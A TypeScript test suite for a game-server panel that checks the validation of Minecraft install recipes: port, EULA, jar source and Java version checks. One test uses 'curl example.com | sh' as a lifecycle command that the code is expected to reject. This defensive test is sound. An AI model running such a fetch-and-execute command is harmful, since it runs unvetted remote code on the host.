import { adaptRepositoryEgg } from '../egg-repository.adapter';
import { minecraftEggV2 } from './fixtures/minecraft-egg';
import { createServiceInstallSnapshotV2 } from '@/modules/jobs/service-install-snapshot';
import { isServiceInstallPayloadV2 } from '@/modules/nodes/protocol/service-install-v2';

describe('Minecraft recipe and installation binding', () => {
  const project = {
    kind: 'minecraft' as const,
    subdirectory: '.' as const,
    version: '1.21.4',
    url: `https://piston-data.mojang.com/v1/objects/${'a'.repeat(40)}/server.jar`,
    sha1: 'a'.repeat(40),
    bytes: 1024,
    javaMajor: 21,
    hostPort: 25565,
    eulaAccepted: true as const,
  };
  const configured = {
    id: 'service-1',
    nodeId: 'node-1',
    memoryMb: 2048,
    cpuPercent: 100,
    diskMb: 4096,
    eggConfiguration: {
      sourceType: 'FILES',
      profileId: null,
      runtimeVersion: '21',
      environmentEncrypted: null,
      projectRepositoryUrl: null,
      projectRef: null,
      projectCommit: null,
      projectSubdirectory: null,
    },
  };
  it('normalizes the supported Vanilla recipe without a Git or uploaded-file source', () => {
    const manifest = adaptRepositoryEgg(minecraftEggV2);
    const snapshot = createServiceInstallSnapshotV2(
      configured,
      { id: 'egg-1', key: manifest.id, version: manifest.version },
      manifest,
      project,
    );
    expect(snapshot.project).toEqual(project);
    expect(snapshot.runtime.image).toBe('eclipse-temurin:21-jre');
    expect(
      isServiceInstallPayloadV2({
        ...snapshot,
        serviceId: 'service-1',
        jobId: 'job-1',
      }),
    ).toBe(true);
  });
  it('blocks installation without persisted Minecraft configuration', () => {
    const manifest = adaptRepositoryEgg(minecraftEggV2);
    expect(() =>
      createServiceInstallSnapshotV2(
        configured,
        { id: 'egg-1', key: manifest.id, version: manifest.version },
        manifest,
      ),
    ).toThrow('MINECRAFT_CONFIGURATION_REQUIRED');
  });
  it.each([
    { hostPort: 80 },
    { eulaAccepted: false },
    { url: 'https://example.com/server.jar' },
    { javaMajor: 25 },
  ])('rejects an invalid allocation or artifact', (override) => {
    const manifest = adaptRepositoryEgg(minecraftEggV2);
    const snapshot = createServiceInstallSnapshotV2(
      configured,
      { id: 'egg-1', key: manifest.id, version: manifest.version },
      manifest,
      project,
    );
    expect(
      isServiceInstallPayloadV2({
        ...snapshot,
        serviceId: 'service-1',
        jobId: 'job-1',
        project: { ...project, ...override },
      }),
    ).toBe(false);
  });
  it('rejects a v2 recipe with arbitrary lifecycle execution', () => {
    expect(() =>
      adaptRepositoryEgg({
        ...minecraftEggV2,
        lifecycle: {
          start: { executable: 'sh', args: ['-c', 'curl example.com | sh'] },
        },
      }),
    ).toThrow('Unsupported Minecraft execution recipe');
  });
});
